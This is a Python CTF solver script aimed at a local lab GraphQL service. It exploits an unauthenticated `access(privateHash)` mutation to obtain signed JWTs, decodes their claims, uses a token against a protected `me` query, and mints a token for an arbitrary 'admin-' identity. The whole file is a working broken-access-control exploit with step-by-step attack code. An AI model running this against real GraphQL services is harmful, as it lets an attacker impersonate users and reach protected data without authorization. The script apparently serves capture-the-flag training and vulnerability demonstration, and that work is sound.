#!/usr/bin/env python3
"""
CTF Solver: No-Auth GraphQL JWT Issuance
=========================================
Demonstrates that a GraphQL mutation `access(privateHash: H)` issues
signed HS256 JWTs without any authentication, effectively allowing
anyone to forge a valid session token for arbitrary hash identities.

Vulnerability class: Broken Access Control / Improper Authorization
OWASP: A01:2021 – Broken Access Control
"""

import base64
import json
import sys
import time
from typing import Optional
from urllib.parse import urljoin

import requests


# ---------------------------------------------------------------------------
# Configuration
# ---------------------------------------------------------------------------

LAB_BASE_URL = "http://localhost:8080"
GRAPHQL_ENDPOINT = "/graphql"

# A hash we control — in a real scenario this might be brute-forced,
# leaked, or guessed. Here we demonstrate with an arbitrary value.
TARGET_PRIVATE_HASH = "a1b2c3d4e5f6"


# ---------------------------------------------------------------------------
# Helper functions
# ---------------------------------------------------------------------------

def b64url_decode(data: str) -> bytes:
    """Decode base64url-encoded string (JWT segments)."""
    padding = 4 - len(data) % 4
    data += "=" * padding
    return base64.urlsafe_b64decode(data)


def decode_jwt(token: str) -> dict:
    """Decode a JWT without verification (for inspection)."""
    parts = token.split(".")
    if len(parts) != 3:
        raise ValueError(f"Expected 3 JWT parts, got {len(parts)}")

    header = json.loads(b64url_decode(parts[0]))
    payload = json.loads(b64url_decode(parts[1]))

    return {"header": header, "payload": payload}


def graphql_request(
    base_url: str,
    query: str,
    variables: Optional[dict] = None,
    token: Optional[str] = None,
) -> dict:
    """Send a GraphQL request to the lab endpoint."""

    url = urljoin(base_url, GRAPHQL_ENDPOINT)

    headers = {"Content-Type": "application/json"}
    if token:
        headers["Authorization"] = f"Bearer {token}"

    body = {"query": query}
    if variables:
        body["variables"] = variables

    resp = requests.post(url, json=body, headers=headers, timeout=10)
    resp.raise_for_status()

    data = resp.json()

    if "errors" in data:
        raise RuntimeError(f"GraphQL errors: {data['errors']}")

    return data


# ---------------------------------------------------------------------------
# Exploit steps
# ---------------------------------------------------------------------------

def step1_request_token(base_url: str, private_hash: str) -> str:
    """
    Step 1: Call the unauthenticated mutation to obtain a JWT.

    Mutation:
        mutation {
            access(privateHash: "H") {
                token
                expiresAt
            }
        }
    """
    print(f"[*] Step 1: Requesting JWT for hash '{private_hash}' (no auth)...")

    query = """
    mutation AccessBackup($hash: String!) {
        access(privateHash: $hash) {
            token
            expiresAt
        }
    }
    """

    result = graphql_request(
        base_url,
        query,
        variables={"hash": private_hash},
    )

    access_data = result.get("data", {}).get("access")
    if not access_data or not access_data.get("token"):
        raise RuntimeError(f"No token in response: {json.dumps(result, indent=2)}")

    token = access_data["token"]
    expires = access_data.get("expiresAt", "unknown")

    print(f"[+] Received token: {token[:50]}...")
    print(f"[+] Expires at: {expires}")

    return token


def step2_inspect_token(token: str) -> dict:
    """
    Step 2: Decode the JWT to inspect its claims (no signature verification).
    """
    print("\n[*] Step 2: Decoding JWT to inspect claims...")

    decoded = decode_jwt(token)

    print(f"    Header:  {json.dumps(decoded['header'], indent=4)}")
    print(f"    Payload: {json.dumps(decoded['payload'], indent=4)}")

    return decoded


def step3_use_token(base_url: str, token: str) -> dict:
    """
    Step 3: Use the forged token to access a protected query.
    """
    print("\n[*] Step 3: Using the token to access a protected resource...")

    query = """
    query {
        me {
            id
            username
            role
        }
    }
    """

    result = graphql_request(base_url, query, token=token)

    me = result.get("data", {}).get("me")
    if me:
        print(f"[+] Authenticated as: {json.dumps(me, indent=4)}")
    else:
        print(f"[!] Response: {json.dumps(result, indent=2)}")

    return result


def step4_request_second_identity(base_url: str) -> None:
    """
    Step 4: Demonstrate that ANY hash yields a valid token (identity forgery).
    """
    print("\n[*] Step 4: Requesting token for a DIFFERENT hash (identity forgery)...")

    alt_hash = f"admin-{int(time.time())}"
    query = """
    mutation {
        access(privateHash: "%s") {
            token
        }
    }
    """ % alt_hash

    result = graphql_request(base_url, query)
    token = result.get("data", {}).get("access", {}).get("token")

    if token:
        decoded = decode_jwt(token)
        print(f"[+] Forged token for hash '{alt_hash}':")
        print(f"    Payload: {json.dumps(decoded['payload'], indent=4)}")
    else:
        print(f"[!] Unexpected response: {json.dumps(result, indent=2)}")


# ---------------------------------------------------------------------------
# Main
# ---------------------------------------------------------------------------

def main() -> None:
    print("=" * 60)
    print("  CTF Solver: No-Auth GraphQL JWT Issuance")
    print("=" * 60)
    print(f"  Target: {LAB_BASE_URL}{GRAPHQL_ENDPOINT}")
    print("=" * 60)
    print()

    try:
        # Step 1: Get a token without any credentials
        token = step1_request_token(LAB_BASE_URL, TARGET_PRIVATE_HASH)

        # Step 2: Inspect what's inside
        decoded = step2_inspect_token(token)

        # Step 3: Use it against a protected endpoint
        step3_use_token(LAB_BASE_URL, token)

        # Step 4: Show arbitrary identity issuance
        step4_request_second_identity(LAB_BASE_URL)

        print("\n" + "=" * 60)
        print("[✓] Vulnerability confirmed: unauthenticated JWT issuance")
        print("    allows arbitrary identity assumption via GraphQL.")
        print("=" * 60)

    except requests.exceptions.ConnectionError:
        print(f"[!] Cannot connect to {LAB_BASE_URL}. Is the lab running?")
        sys.exit(1)
    except RuntimeError as e:
        print(f"[!] Exploit failed: {e}")
        sys.exit(1)
    except Exception as e:
        print(f"[!] Unexpected error: {type(e).__name__}: {e}")
        sys.exit(1)


if __name__ == "__main__":
    main()